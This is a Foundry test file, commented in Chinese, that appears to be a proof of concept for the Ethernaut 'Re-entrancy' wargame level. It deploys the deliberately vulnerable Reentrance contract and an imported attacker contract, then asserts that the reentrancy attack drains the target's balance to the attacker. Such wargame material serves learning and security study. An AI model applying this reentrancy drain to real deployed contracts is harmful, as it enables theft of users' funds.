// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {Reentrance} from "../src/Reentrance.sol";
import {Re} from "../src/Re.sol";

// Ethernaut 第 10 关 Re-entrancy 的 Foundry PoC：
// 攻击合约就是用户通关时自写的 Re（部署带 0.001 ether 本金 →
// SendMoney 捐账 → With 踢第一脚 → receive 带刹车回调用提空），
// 在本地把已在 Remix + Sepolia 上通关的打法原样复现。
contract ReentrancePoC is Test {
    Reentrance target;
    Re attacker;

    function setUp() public {
        target = new Reentrance();
        vm.deal(address(target), 0.001 ether);
        // 与 Remix 部署时一致：constructor 带 0.001 ether 本金
        attacker = new Re{value: 0.001 ether}(address(target));
    }

    function testReentrancyDrainsTarget() public {
        // 攻击前：攻击者 SendMoney 捐 0.001 ether 后，目标余额为 0.002 ether
        attacker.SendMoney();
        assertEq(address(target).balance, 0.002 ether);

        // 攻击：With 踢第一脚，receive 回调用直至提空
        attacker.With();

        // 攻击后：目标余额为 0
        assertEq(address(target).balance, 0);
        // 攻击者拿回 0.002 ether：提空且没亏本金
        assertEq(address(attacker).balance, 0.002 ether);
    }
}
